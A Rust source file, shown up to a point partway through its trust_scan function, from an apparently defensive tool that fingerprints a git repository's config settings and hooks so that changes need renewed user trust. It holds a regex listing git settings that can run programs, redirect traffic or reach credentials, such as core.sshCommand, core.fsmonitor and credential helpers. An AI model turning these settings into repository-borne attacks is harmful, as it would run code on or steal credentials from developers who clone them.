//! What a repository would run if Automatic ran git there with the user's
//! own config: its repository-scope settings and the hook files git would
//! run. Its fingerprint goes into the folder's trust record, so a change to
//! any of them asks for trust again before the next git action.
//!
//! The scan fails closed. It fingerprints every repository-scope setting
//! (local, worktree, files those include, and each submodule's), except a
//! short list git itself writes in normal use that cannot run a program,
//! send traffic elsewhere or rewrite local refs, branch variables git never
//! reads, such as a session's start branch ([`needs_no_trust`]), and a
//! submodule's address when it repeats the one its git folder already has
//! ([`without_repeated_submodule_addresses`]). A list of known risky keys
//! only decides the order the trust notice shows them in, so a key missing
//! from it is still fingerprinted.
//!
//! Submodules count too: a write such as `git add` or `git stash` runs git
//! inside each submodule with that submodule's own config and hooks. So
//! the scan also reads every submodule git folder: those under the shared
//! `<git dir>/modules/` and a linked worktree's own, nested ones included,
//! whether or not the checked-out branch has the submodule. A `modules/`
//! folder it cannot read in full makes the repository one that cannot be
//! trusted. A git folder kept anywhere else, such as a `.git` folder inside
//! a submodule's checkout, is found only through the index, so not while
//! the checked-out branch lacks that submodule. The writes that can bring
//! such a submodule back leave out the summary for which git would go into
//! it (`WriteRepo::switch_with`, `stash_apply` and `pull`), and the scan
//! before the next write finds it.
//!
//! The scan only reads. Settings come from `git config` through the read
//! builder, which runs no program, and hooks are listed and hashed as files.
//! Parsing and hashing are pure.

use std::path::{Path, PathBuf};

use serde::Serialize;
use sha2::{Digest, Sha256};

use super::GitRepo;

/// Settings the trust notice calls out first, as `git config` prints keys:
/// section and variable names in lower case. Each is known to run a
/// program, point git at other files, or send traffic to another host. Only
/// the order of the notice depends on this list: every setting outside
/// [`needs_no_trust`] is fingerprinted, listed or not.
const RISKY_KEYS: &str = r"^(core\.(sshcommand|hookspath|fsmonitor|worktree|askpass|gitproxy|alternaterefscommand|editor|pager)|credential\..*|remote\..*\.(url|pushurl|vcs|proxy|uploadpack|receivepack|promisor|partialclonefilter|fetch|push|mirror)|url\..*\.(insteadof|pushinsteadof)|protocol\..*|http\..*|extensions\.partialclone|filter\..*|diff\.external|diff\..*\.(textconv|command)|merge\..*\.driver|gpg\.program|gpg\..*\.program|gpg\.ssh\.defaultkeycommand|hook\..*|include\..*|includeif\..*|sequence\.editor|uploadpack\..*|receive\..*)$";

/// Whether `key` is on [`RISKY_KEYS`].
fn is_known_risky(key: &str) -> bool {
    static RISKY: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    RISKY
        .get_or_init(|| regex::Regex::new(RISKY_KEYS).expect("RISKY_KEYS is a valid pattern"))
        .is_match(key)
}

/// Keys git itself writes for a normal repository whose values cannot run
/// a program, send traffic elsewhere or rewrite local refs.
const PLAIN_KEYS: [&str; 12] = [
    "core.repositoryformatversion",
    "core.filemode",
    "core.bare",
    "core.logallrefupdates",
    "core.ignorecase",
    "core.precomposeunicode",
    "core.symlinks",
    "user.name",
    "user.email",
    "extensions.objectformat",
    "extensions.worktreeconfig",
    "extensions.refstorage",
];

/// The `branch.<name>.<variable>` variables git itself reads, as
/// `git config` prints them (lower case). Any other variable under a
/// branch belongs to another tool, such as Automatic's own start branch
/// ([`super::branches::START_BRANCH_KEY`]), `gh`'s `gh-merge-base` or VS
/// Code's `vscode-merge-base`, and git never acts on it. Add a variable
/// here when git learns a new one.
const GIT_BRANCH_VARIABLES: [&str; 6] = ["remote", "pushremote", "merge", "mergeoptions", "rebase", "description"];

/// Whether a repository-scope setting needs no trust: one of
/// [`PLAIN_KEYS`], a branch's upstream that names a remote this config
/// defines (`branch.<b>.remote`, `branch.<b>.merge` to a branch,
/// `branch.<b>.rebase` true, false or merges), or a remote's standard fetch
/// refspec, `+refs/heads/*:refs/remotes/<name>/*`. git writes these itself
/// on clone, branch creation and `push -u`, so the app's own actions never
/// ask for trust again. A branch variable git does not read
/// ([`GIT_BRANCH_VARIABLES`]) needs no trust either: Automatic writes one
/// for every session branch and removes it with the branch, and other tools
/// do the same, so counting them asked for trust after every session.
/// `submodule.<name>.active` set to true or false needs none. It can only
/// make git visit a submodule or skip it, and the scan reads the settings
/// and hooks of the same submodule git folders whether it is on or off. As
/// a second guard, the trusted commands
/// turn `submodule.recurse` off, so no write checks a submodule out
/// ([`crate::core::git_guard::trusted_write_command`]).
/// `submodule.<name>.update` can hold a command, so it counts. That leaves
/// a limit: when `.gitmodules` sets `update`, `git submodule deinit` and
/// `git submodule update --init` remove and rewrite that setting, so they
/// still ask for trust again. `remotes` are the remotes this config
/// defines. Every other setting is fingerprinted.
pub(crate) fn needs_no_trust(key: &str, value: &str, remotes: &std::collections::BTreeSet<String>) -> bool {
    needs_no_trust_in(FINGERPRINT_FORM, key, value, remotes)
}

/// [`needs_no_trust`] by the rules of fingerprint form `form`, 2 or later.
fn needs_no_trust_in(form: u32, key: &str, value: &str, remotes: &std::collections::BTreeSet<String>) -> bool {
    if PLAIN_KEYS.contains(&key) {
        return !value.chars().any(char::is_control);
    }
    if let Some((branch, variable)) = key.strip_prefix("branch.").and_then(|r| r.rsplit_once('.')) {
        if branch.is_empty() {
            return false;
        }
        return match variable {
            "remote" => remotes.contains(value),
            "merge" => value.strip_prefix("refs/heads/").is_some_and(|b| super::validate::check_branch(b).is_ok()),
            "rebase" => matches!(value, "true" | "false" | "merges"),
            other => form >= 3 && !GIT_BRANCH_VARIABLES.contains(&other),
        };
    }
    if let Some((name, "fetch")) = key.strip_prefix("remote.").and_then(|r| r.rsplit_once('.')) {
        return value == format!("+refs/heads/*:refs/remotes/{name}/*");
    }
    if let Some((_, "active")) = key.strip_prefix("submodule.").and_then(|r| r.rsplit_once('.')) {
        return form >= 4 && matches!(value, "true" | "false");
    }
    false
}

/// `settings`, the repository's own, without each `submodule.<name>.url`
/// that repeats an address already in the fingerprint: the one git cloned
/// the submodule's git folder from ([`cloned_from`]). `modules` holds the
/// submodule folders every worktree shares, by submodule name, with their
/// settings.
///
/// Worktrees share one config file, so `git submodule deinit` in any of
/// them removes this setting for all, and `git submodule update --init`
/// writes it back. The submodule's git folder stays through both. An
/// address that differs, or one for a submodule with no shared git folder,
/// is kept: git would clone from it. So is every address of a submodule
/// that has more than one, because git uses the last.
fn without_repeated_submodule_addresses(
    settings: Vec<ScopedSetting>,
    modules: &std::collections::BTreeMap<String, &[ScopedSetting]>,
) -> Vec<ScopedSetting> {
    let mut addresses: std::collections::BTreeMap<String, usize> = Default::default();
    for s in settings.iter().filter(|s| submodule_address_name(&s.key).is_some()) {
        *addresses.entry(s.key.clone()).or_default() += 1;
    }
    let repeats = |s: &ScopedSetting| {
        let Some(name) = submodule_address_name(&s.key) else {
            return false;
        };
        if addresses.get(&s.key) != Some(&1) {
            return false;
        }
        let Some(module) = modules.get(name) else {
            return false;
        };
        cloned_from(module) == Some(s.value.as_str())
    };
    settings.iter().filter(|s| !repeats(s)).cloned().collect()
}

/// The address a submodule's git folder was cloned from, by its settings:
/// `origin`'s, or its only remote's when none is called `origin`
/// (`clone.defaultRemoteName` renames it). `None` when that remote has more
/// than one address, or when nothing says which remote it is.
fn cloned_from(module: &[ScopedSetting]) -> Option<&str> {
    let addresses = |wanted: &dyn Fn(&str) -> bool| -> Vec<&str> {
        module.iter().filter(|m| wanted(&m.key)).map(|m| m.value.as_str()).collect()
    };
    let mut found = addresses(&|key| key == "remote.origin.url");
    if found.is_empty() {
        found = addresses(&|key| key.starts_with("remote.") && key.ends_with(".url"));
    }
    match found.as_slice() {
        [address] => Some(address),
        _ => None,
    }
}

/// The submodule's name in a `submodule.<name>.url` key.
fn submodule_address_name(key: &str) -> Option<&str> {
    key.strip_prefix("submodule.")?.strip_suffix(".url")
}

/// The remotes `settings` define with an address, by group: the
/// repository's own (`local` and `worktree`), or one submodule's.
fn remote_names(settings: &[ScopedSetting], group: &str) -> std::collections::BTreeSet<String> {
    settings
        .iter()
        .filter(|s| scope_group(&s.scope) == group)
        .filter_map(|s| s.key.strip_prefix("remote.")?.strip_suffix(".url").map(str::to_string))
        .collect()
}

/// The repository's own scopes are one group; each submodule is its own.
fn scope_group(scope: &str) -> &str {
    if scope.starts_with(SUBMODULE_SCOPE) {
        scope
    } else {
        "repository"
    }
}

/// The repository-scope settings of `all` that the fingerprint covers:
/// every one except those that [`needs_no_trust`].
pub(crate) fn fingerprinted(all: Vec<ScopedSetting>) -> Vec<ScopedSetting> {
    fingerprinted_in(FINGERPRINT_FORM, all)
}

/// [`fingerprinted`] by the rules of fingerprint form `form`, 2 or later.
fn fingerprinted_in(form: u32, all: Vec<ScopedSetting>) -> Vec<ScopedSetting> {
    let all: Vec<ScopedSetting> = all.into_iter().filter(from_repository).collect();
    let mut groups: std::collections::BTreeMap<String, std::collections::BTreeSet<String>> = Default::default();
    for s in &all {
        let group = scope_group(&s.scope).to_string();
        if let std::collections::btree_map::Entry::Vacant(slot) = groups.entry(group) {
            let names = remote_names(&all, slot.key());
            slot.insert(names);
        }
    }
    all.into_iter()
        .filter(|s| !needs_no_trust_in(form, &s.key, &s.value, &groups[scope_group(&s.scope)]))
        .collect()
}

/// A remote whose address is a folder on this computer. Pushing there runs
/// that repository's receive-side hooks, so the notice names it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct LocalRemote {
    pub name: String,
    pub path: String,
}

/// Whether git treats a remote address as a folder on this computer. Fails
/// closed: anything that may be local counts.
///
/// - `file:` in any case, with or without `//` (git reads `file:x` as an
///   SSH host named `file`, but it is never what a user means by one);
/// - an address with no `://` whose first `:` comes after a `/`, or that
///   has no `:` at all: absolute and relative paths, `~` paths;
/// - a Windows drive path such as `C:\repo` or `C:repo`.
///
/// `%`-escapes need no decoding: they change only the path, not whether it
/// is one. Pass the address after git's `insteadOf` rewrites.
pub fn is_local_address(url: &str) -> bool {
    let url = url.trim();
    // Bytes, not a str slice: a multibyte character across byte 5 must not
    // panic.
    if url.as_bytes().get(..5).is_some_and(|p| p.eq_ignore_ascii_case(b"file:")) {
        return true;
    }
    if url.contains("://") {
        return false;
    }
    let bytes = url.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        return true;
    }
    match (url.find(':'), url.find('/')) {
        (None, _) => true,
        (Some(colon), Some(slash)) => slash < colon,
        (Some(_), None) => false,
    }
}

/// Submodule git folders the scan reads. A repository with more cannot be
/// trusted for git actions.
pub const MAX_SUBMODULES: usize = 200;
/// How deep nested submodules are followed under `modules/`.
const MAX_SUBMODULE_DEPTH: usize = 8;

/// Hook files a trusted hooks folder may hold. A folder with more cannot be
/// trusted: a partial hash would let a change hide.
pub const MAX_HOOK_FILES: usize = 200;
/// The largest hook file a trusted folder may hold. Each hook is hashed in
/// full, so a larger one makes the folder one that cannot be trusted.
pub const MAX_HOOK_BYTES: u64 = 4 * 1024 * 1024;
/// The fingerprint form as a number, kept in each trust record. A record
/// of an older form means Automatic's check changed, not the repository.
/// Version 1 covered only the known risky settings; version 2 covers every
/// setting outside [`needs_no_trust`]; version 3 leaves out the branch
/// variables git does not read ([`GIT_BRANCH_VARIABLES`]); version 4 leaves
/// out `submodule.<name>.active`, and `submodule.<name>.url` when it
/// repeats the submodule's own address
/// ([`without_repeated_submodule_addresses`]).
///
/// Raising this must not ask the user again about a repository that did not
/// change. Add the form it replaces to [`CARRIED_FORMS`], and keep that
/// form's rules in [`needs_no_trust_in`] and [`older_fingerprints`].
pub const FINGERPRINT_FORM: u32 = 4;
/// The older forms a scan still computes, so a record of one is carried to
/// [`FINGERPRINT_FORM`] when it matches exactly. Form 1 is left out: it did
/// not cover every setting, so its match cannot show that nothing else
/// changed.
pub const CARRIED_FORMS: [u32; 2] = [2, 3];

/// One thing the repository would run or redirect.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GitTrustItem {
    pub kind: GitTrustKind,
    /// The setting, such as `core.sshCommand`, or the hook's file name.
    pub name: String,
    /// The setting's value, or the hook file's path. Shown in full, except
    /// a password in an address-valued setting (see [`shown_value`]).
    pub detail: String,
    /// The submodule's path, from the top of the repository, when the
    /// setting or hook is a submodule's. `None` for the repository's own.
    pub submodule: Option<String>,
    /// A setting known to run a program, read other files or send traffic
    /// elsewhere, or a hook. The notice shows these first.
    pub risky: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub enum GitTrustKind {
    /// A repository-scope git setting.
    Setting,
    /// A hook file git runs.
    Hook,
}

/// What git actions would run in the repository, and a fingerprint of it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct GitTrustScan {
    pub items: Vec<GitTrustItem>,
    /// The hooks folder held more than [`MAX_HOOK_FILES`] files, so the
    /// list shows only some.
    pub hooks_truncated: bool,
    /// Why this repository cannot be trusted for git actions at all, such
    /// as a hook file too large to hash. Git actions are refused while set.
    pub untrustable: Option<String>,
    /// The folder git looks in for hooks.
    pub hooks_path: String,
    /// Submodule git folders the scan read.
    pub submodules: usize,
    /// The repository's remotes whose address is a folder on this computer.
    pub local_remotes: Vec<LocalRemote>,
    /// Gitlinks in the indexes the scan read, checked out or not. Writes
    /// add the submodule guards whenever there is one.
    #[serde(skip)]
    pub(crate) gitlinks: usize,
    /// Sent back to trust the folder, and kept in its trust record.
    pub fingerprint: String,
    /// The fingerprint by the rules of each of [`CARRIED_FORMS`], by form.
    /// Used only to carry an older trust record over.
    #[serde(skip)]
    pub older_fingerprints: std::collections::BTreeMap<u32, String>,
    /// In a linked worktree, the fingerprint its repository's main
    /// checkout would have, when the worktree adds nothing to it. Running
    /// `git submodule update` in a worktree gives it a submodule git folder
    /// of its own, whose `core.worktree` must name the worktree's copy of
    /// the submodule, so its [`GitTrustScan::fingerprint`] can never match
    /// the main checkout's. This is set only when each such folder matches
    /// the main checkout's folder for the same submodule: every setting is
    /// one that folder has, except a `core.worktree` naming this worktree's
    /// checkout of the submodule (or, while the checked-out branch has no
    /// such submodule, any folder inside this worktree), and every hook is
    /// one that folder has, byte for byte. `None` in a main checkout, or
    /// when anything else differs.
    #[serde(skip)]
    pub main_checkout_fingerprint: Option<String>,
    /// Filters a submodule defines that no config of the repository or the
    /// user defines. Writes turn them off, as a second guard.
    #[serde(skip)]
    pub(crate) submodule_only_filters: Vec<String>,
    /// What the fingerprint was made from, so a change can be checked
    /// against it ([`GitTrustScan::same_except_remote`]).
    #[serde(skip)]
    pub(crate) parts: ScanParts,
}

/// The settings and hooks a fingerprint is made from.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub(crate) struct ScanParts {
    settings: Vec<ScopedSetting>,
    hooks: Vec<HookFile>,
    hooks_truncated: bool,
}

/// The remote a change in the Git area touched, and what its addresses
/// must be after it, for [`GitTrustScan::same_except_remote`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum ChangedRemote<'a> {
    /// Its addresses were added or changed: it must now have exactly one
    /// `url`, equal to `url`, and one `pushurl` equal to `push_url`, or none
    /// when that is `None`.
    Addresses {
        name: &'a str,
        url: &'a str,
        push_url: Option<&'a str>,
    },
    /// It was renamed: every setting of `from` must now be `to`'s, values
    /// unchanged, and `from` must have none left.
    Renamed { from: &'a str, to: &'a str },
    /// It was removed: it must have no settings left.
    Removed(&'a str),
}

impl GitTrustScan {
    /// Whether `after` differs from this scan only by the change `changed`
    /// describes, with the remote's addresses exactly as it says. Hooks,
    /// submodules and every other setting must match exactly. Any other
    /// address, an extra one, or any other change means no: the folder then
    /// needs trust again. For a remote change the user made through the Git
    /// area, which then keeps the folder's trust.
    pub(crate) fn same_except_remote(&self, after: &GitTrustScan, changed: ChangedRemote<'_>) -> bool {
        if self.untrustable.is_some() || after.untrustable.is_some() {
            return false;
        }
        let local = |s: &ScopedSetting| s.scope == "local";
        let is_address = |s: &ScopedSetting, name: &str| {
            local(s) && (s.key == format!("remote.{name}.url") || s.key == format!("remote.{name}.pushurl"))
        };
        let mut before: Vec<ScopedSetting> = Vec::new();
        let mut now: Vec<ScopedSetting> = after.parts.settings.clone();
        for setting in &self.parts.settings {
            let mut s = setting.clone();
            match changed {
                ChangedRemote::Addresses { name, .. } if is_address(&s, name) => continue,
                ChangedRemote::Removed(gone) if local(&s) && s.key.starts_with(&format!("remote.{gone}.")) => continue,
                ChangedRemote::Renamed { from, to } if local(&s) => {
                    if let Some(rest) = s.key.strip_prefix(&format!("remote.{from}.")) {
                        s.key = format!("remote.{to}.{rest}");
                    }
                }
                _ => {}
            }
            before.push(s);
        }
        if let ChangedRemote::Addresses { name, url, push_url } = changed {
            let (addresses, rest): (Vec<ScopedSetting>, Vec<ScopedSetting>) = now.into_iter().partition(|s| is_address(s, name));
            let values = |variable: &str| -> Vec<&str> {
                let key = format!("remote.{name}.{variable}");
                addresses.iter().filter(|s| s.key == key).map(|s| s.value.as_str()).collect()
            };
            if values("url") != [url] || values("pushurl") != push_url.into_iter().collect::<Vec<_>>() {
                return false;
            }
            now = rest;
        }
        fingerprint(&before, &self.parts.hooks, self.parts.hooks_truncated)
            == fingerprint(&now, &after.parts.hooks, after.parts.hooks_truncated)
    }
}

/// A setting as `git config --show-scope -z` printed it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct ScopedSetting {
    pub(crate) scope: String,
    pub(crate) key: String,
    pub(crate) value: String,
}

/// Parse `git config --show-scope -z --get-regexp` output: records of
/// `scope NUL key LF value NUL`, where a key with no value has no LF.
pub(crate) fn parse_scoped_settings(output: &[u8]) -> Vec<ScopedSetting> {
    let text = String::from_utf8_lossy(output);
    let mut parts = text.split('\0');
    let mut settings = Vec::new();
    while let (Some(scope), Some(entry)) = (parts.next(), parts.next()) {
        if scope.is_empty() {
            break;
        }
        let (key, value) = entry.split_once('\n').unwrap_or((entry, ""));
        settings.push(ScopedSetting {
            scope: scope.to_string(),
            key: key.to_string(),
            value: value.to_string(),
        });
    }
    settings
}

/// The scope given to a submodule's settings: `submodule <path>`.
const SUBMODULE_SCOPE: &str = "submodule ";

/// Whether a setting comes from the repository: its own config file, its
/// worktree config, a submodule's config, or a file one of them includes.
/// User, system and command line settings are the user's own.
fn from_repository(setting: &ScopedSetting) -> bool {
    setting.scope == "local"
        || setting.scope == "worktree"
        || setting.scope.starts_with(SUBMODULE_SCOPE)
}

/// A hook file: its name, path and a hash of its content.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct HookFile {
    pub(crate) name: String,
    pub(crate) path: String,
    pub(crate) digest: String,
    /// The submodule it belongs to, if any.
    pub(crate) submodule: Option<String>,
}

/// The fingerprint of `settings` (repository scope only) and `hooks`. The
/// order of either list does not change it.
pub(crate) fn fingerprint(
    settings: &[ScopedSetting],
    hooks: &[HookFile],
    hooks_truncated: bool,
) -> String {
    fingerprint_in(FINGERPRINT_FORM, settings, hooks, hooks_truncated)
}

/// [`fingerprint`] marked as form `form`, so a record of one form never
/// matches another by chance. `settings` are those that form covers.
fn fingerprint_in(form: u32, settings: &[ScopedSetting], hooks: &[HookFile], hooks_truncated: bool) -> String {
    let mut records: Vec<String> = settings
        .iter()
        .filter(|s| from_repository(s))
        .map(|s| format!("setting\0{}\0{}\0{}", s.scope, s.key, s.value))
        .collect();
    records.extend(hooks.iter().map(|h| {
        format!(
            "hook\0{}\0{}\0{}\0{}",
            h.name,
            h.path,
            h.digest,
            h.submodule.as_deref().unwrap_or("")
        )
    }));
    records.sort();
    let mut hash = Sha256::new();
    hash.update(format!("automatic-git-trust-v{form}"));
    for record in &records {
        hash.update(record.as_bytes());
        hash.update([0xff]);
    }
    hash.update(if hooks_truncated { b"more" } else { b"done" });
    hex::encode(hash.finalize())
}

/// The fingerprint by the rules of each of [`CARRIED_FORMS`]. `own` holds
/// every setting git listed for the repository, and `submodules` every one
/// of each submodule, before any rule left some out. `hooks` are all the
/// hooks the scan read.
fn older_fingerprints(
    own: &[ScopedSetting],
    submodules: &[ScannedSubmodule],
    hooks: &[HookFile],
    hooks_truncated: bool,
) -> std::collections::BTreeMap<u32, String> {
    CARRIED_FORMS
        .into_iter()
        .map(|form| {
            let mut settings = fingerprinted_in(form, own.to_vec());
            for sub in submodules {
                settings.extend(fingerprinted_in(form, sub.all_settings.clone()));
            }
            (form, fingerprint_in(form, &settings, hooks, hooks_truncated))
        })
        .collect()
}

/// The items the GUI lists: known risky settings first, then hooks, then
/// every other fingerprinted setting, each group in the order git printed
/// it. Keys are never changed; values only by [`shown_value`].
pub(crate) fn trust_items(settings: &[ScopedSetting], hooks: &[HookFile]) -> Vec<GitTrustItem> {
    let setting = |s: &ScopedSetting| GitTrustItem {
        kind: GitTrustKind::Setting,
        name: s.key.clone(),
        detail: shown_value(&s.key, &s.value),
        submodule: s.scope.strip_prefix(SUBMODULE_SCOPE).map(str::to_string),
        risky: is_known_risky(&s.key),
    };
    let ours: Vec<&ScopedSetting> = settings.iter().filter(|s| from_repository(s)).collect();
    let mut items: Vec<GitTrustItem> = ours.iter().filter(|s| is_known_risky(&s.key)).map(|s| setting(s)).collect();
    items.extend(hooks.iter().map(|h| GitTrustItem {
        kind: GitTrustKind::Hook,
        name: h.name.clone(),
        detail: h.path.clone(),
        submodule: h.submodule.clone(),
        risky: true,
    }));
    items.extend(ours.iter().filter(|s| !is_known_risky(&s.key)).map(|s| setting(s)));
    items
}

/// The repository's own remotes whose address is a local folder.
fn local_remotes(settings: &[ScopedSetting]) -> Vec<LocalRemote> {
    let mut found: Vec<LocalRemote> = Vec::new();
    for s in settings.iter().filter(|s| s.scope == "local" || s.scope == "worktree") {
        let Some(rest) = s.key.strip_prefix("remote.") else { continue };
        let Some((name, variable)) = rest.rsplit_once('.') else { continue };
        if matches!(variable, "url" | "pushurl") && is_local_address(&s.value) && !found.iter().any(|r| r.name == name && r.path == s.value) {
            found.push(LocalRemote {
                name: name.to_string(),
                path: s.value.clone(),
            });
        }
    }
    found
}

/// Whether `key` holds an address rather than something git runs: remote
/// addresses, `url.<base>.insteadOf` and proxies. `core.gitProxy` is a
/// command, so it is not one.
fn is_address_key(key: &str) -> bool {
    let last = key.rsplit('.').next().unwrap_or("");
    (key.starts_with("remote.") && matches!(last, "url" | "pushurl" | "proxy"))
        || (key.starts_with("url.") && matches!(last, "insteadof" | "pushinsteadof"))
        || (key.starts_with("http.") && last == "proxy")
}

/// A setting's value as the trust notice shows it: in full, so the user sees
/// exactly what would run. The one exception is a password in an
/// address-valued setting ([`is_address_key`]), which is masked when the
/// value is a plain `scheme://user:password@host` address. A value that is
/// not one, or whose user part holds a character a shell treats
/// specially, is shown as it is, so nothing that could run hides behind
/// the mask.
pub(crate) fn shown_value(key: &str, value: &str) -> String {
    if !is_address_key(key) {
        return value.to_string();
    }
    mask_password(value).unwrap_or_else(|| value.to_string())
}

/// `value` with the password of its `scheme://user:password@` part masked,
/// or `None` when there is none to mask or it does not parse cleanly.
fn mask_password(value: &str) -> Option<String> {
    let (scheme, rest) = value.split_once("://")?;
    let mut chars = scheme.chars();
    let scheme_ok = chars.next().is_some_and(|c| c.is_ascii_alphabetic())
        && chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'));
    if !scheme_ok {
        return None;
    }
    let authority_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let authority = &rest[..authority_end];
    let (userinfo, host) = authority.rsplit_once('@')?;
    let shell_meta = |c: char| c.is_whitespace() || c.is_control() || "$`()'\";|&<>\\".contains(c);
    if userinfo.chars().any(shell_meta) || host.is_empty() || host.chars().any(shell_meta) {
        return None;
    }
    let (user, _password) = userinfo.split_once(':')?;
    Some(format!(
        "{scheme}://{user}:***@{host}{}",
        &rest[authority_end..]
    ))
}

/// Every file in `dir` that git could run as a hook: any file not named
/// `*.sample`, sorted by name, each hashed in full. A missing folder has
/// none. The reason is set, and the folder cannot be trusted, when it holds
/// more than [`MAX_HOOK_FILES`] such files or one larger than
/// [`MAX_HOOK_BYTES`]. The list then holds the first [`MAX_HOOK_FILES`],
/// for display only.
pub(crate) fn list_hooks(dir: &Path) -> Result<(Vec<HookFile>, Option<String>), String> {
    list_hooks_capped(dir, MAX_HOOK_FILES, MAX_HOOK_BYTES)
}

/// [`list_hooks`] with the caps passed in, for tests.
pub(crate) fn list_hooks_capped(
    dir: &Path,
    max_files: usize,
    max_bytes: u64,
) -> Result<(Vec<HookFile>, Option<String>), String> {
    let entries = match std::fs::read_dir(dir) {
        Ok(entries) => entries,
        Err(e)
            if e.kind() == std::io::ErrorKind::NotFound
                || e.kind() == std::io::ErrorKind::NotADirectory =>
        {
            return Ok((Vec::new(), None))
        }
        Err(e) => {
            return Err(format!(
                "Could not read the hooks folder {}: {}",
                dir.display(),
                e
            ))
        }
    };
    let mut paths: Vec<PathBuf> = entries
        .filter_map(|entry| entry.ok().map(|e| e.path()))
        .filter(|p| p.is_file())
        .filter(|p| {
            !p.file_name()
                .is_some_and(|n| n.to_string_lossy().ends_with(".sample"))
        })
        .collect();
    paths.sort();
    let mut untrustable = (paths.len() > max_files).then(|| {
        format!(
            "The hooks folder {} holds {} files, more than the {} Automatic checks, so git \
             actions cannot run here. Use a terminal for git in this repository.",
            dir.display(),
            paths.len(),
            max_files
        )
    });
    paths.truncate(max_files);
    let mut hooks = Vec::with_capacity(paths.len());
    for path in &paths {
        let digest = match hash_file(path, max_bytes)? {
            Some(digest) => digest,
            None => {
                untrustable.get_or_insert_with(|| {
                    format!(
                        "The hook {} is larger than {} KB, too large for Automatic to check, so \
                         git actions cannot run here. Use a terminal for git in this repository.",
                        path.display(),
                        max_bytes / 1024
                    )
                });
                "too-large".to_string()
            }
        };
        hooks.push(HookFile {
            name: path
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default(),
            path: path.to_string_lossy().into_owned(),
            digest,
            submodule: None,
        });
    }
    Ok((hooks, untrustable))
}

/// A hash of the whole file. `None` when it is larger than `max_bytes`,
/// judged by what was read, so a file that grows while read still counts.
fn hash_file(path: &Path, max_bytes: u64) -> Result<Option<String>, String> {
    use std::io::Read;
    let file = std::fs::File::open(path)
        .map_err(|e| format!("Could not read the hook {}: {}", path.display(), e))?;
    let mut hash = Sha256::new();
    let mut limited = file.take(max_bytes + 1);
    let mut buf = [0u8; 64 * 1024];
    let mut total: u64 = 0;
    loop {
        let read = limited
            .read(&mut buf)
            .map_err(|e| format!("Could not read the hook {}: {}", path.display(), e))?;
        if read == 0 {
            break;
        }
        total += read as u64;
        hash.update(&buf[..read]);
    }
    if total > max_bytes {
        return Ok(None);
    }
    Ok(Some(hex::encode(hash.finalize())))
}

/// The folder git looks in for hooks: `core.hooksPath` when set, from the
/// top of the work tree when relative, else `hooks` in the common git
/// folder. `configured` is the setting's value with `~` expanded.
pub(crate) fn hooks_dir(configured: Option<&str>, top: &Path, common_dir: &Path) -> PathBuf {
    match configured.filter(|v| !v.is_empty()) {
        Some(value) => {
            let path = PathBuf::from(value);
            if path.is_absolute() {
                path
            } else {
                top.join(path)
            }
        }
        None => common_dir.join("hooks"),
    }
}

/// The work tree's top and the git folders, as absolute paths.
#[derive(Debug, Clone)]
pub(crate) struct WritePaths {
    pub(crate) top: PathBuf,
    /// This checkout's own git folder, which holds its index.
    pub(crate) git_dir: PathBuf,
    /// The folder every worktree shares, which holds hooks and refs.
    pub(crate) common_dir: PathBuf,
}

impl GitRepo {
    /// The work tree's top and git folders. Needs git 2.31.
    pub(crate) fn write_paths(&self) -> Result<WritePaths, String> {
        let out = self.output(
            &[
                "rev-parse",
                "--path-format=absolute",
                "--show-toplevel",
                "--absolute-git-dir",
                "--git-common-dir",
            ],
            "rev-parse",
        )?;
        let text = String::from_utf8_lossy(&out);
        let lines: Vec<&str> = text.lines().collect();
        let [top, git_dir, common_dir] = lines.as_slice() else {
            return Err(format!(
                "git printed paths for {} that Automatic cannot read",
                self.dir.display()
            ));
        };
        Ok(WritePaths {
            top: PathBuf::from(top),
            git_dir: PathBuf::from(git_dir),
            common_dir: PathBuf::from(common_dir),
        })
    }

    /// What git actions would run in this repository and its submodules,
    /// and its fingerprint. Runs no program from the repository.
    pub fn trust_scan(&self) -> Result<GitTrustScan, String> {
        let paths = self.write_paths()?;
        // Every setting, includes followed, so nothing is left out.
        let out = self.output_allowing(&["config", "--show-scope", "-z", "--list"], "config", Some(1))?;
        let all = parse_scoped_settings(&out);
        // Filters the user's own config defines count as theirs.
        let own_filters: std::collections::BTreeSet<String> = all.iter().filter_map(|s| filter_name(&s.key)).collect();
        let mut settings = fingerprinted(all.clone());
        // The value git uses, from any scope, with `~` expanded.
        let configured = self.output_allowing(
            &["config", "--type=path", "--get", "core.hooksPath"],
            "config",
            Some(1),
        )?;
        let configured = String::from_utf8_lossy(&configured)
            .trim_end_matches(['\n', '\r'])
            .to_string();
        let dir = hooks_dir(Some(&configured), &paths.top, &paths.common_dir);
        let (mut hooks, mut untrustable) = list_hooks(&dir)?;
        let hooks_truncated = untrustable.is_some() && hooks.len() >= MAX_HOOK_FILES;

        let find = self.submodule_git_dirs(&paths)?;
        if let Some(problem) = find.problem.clone() {
            untrustable.get_or_insert(problem);
        }
        let submodules = find.dirs;
        let mut submodule_only_filters = std::collections::BTreeSet::new();
        let mut scanned: Vec<ScannedSubmodule> = Vec::with_capacity(submodules.len());
        for sub in &submodules {
            let (sub_all, sub_hooks, reason) = self.scan_submodule(sub)?;
            let sub_settings = fingerprinted(sub_all.clone());
            if let Some(reason) = reason {
                untrustable.get_or_insert(reason);
            }
            submodule_only_filters.extend(
                sub_settings
                    .iter()
                    .filter_map(|s| filter_name(&s.key))
                    .filter(|n| !own_filters.contains(n)),
            );
            scanned.push(ScannedSubmodule {
                dir: sub.clone(),
                settings: sub_settings,
                all_settings: sub_all,
                hooks: sub_hooks,
            });
        }
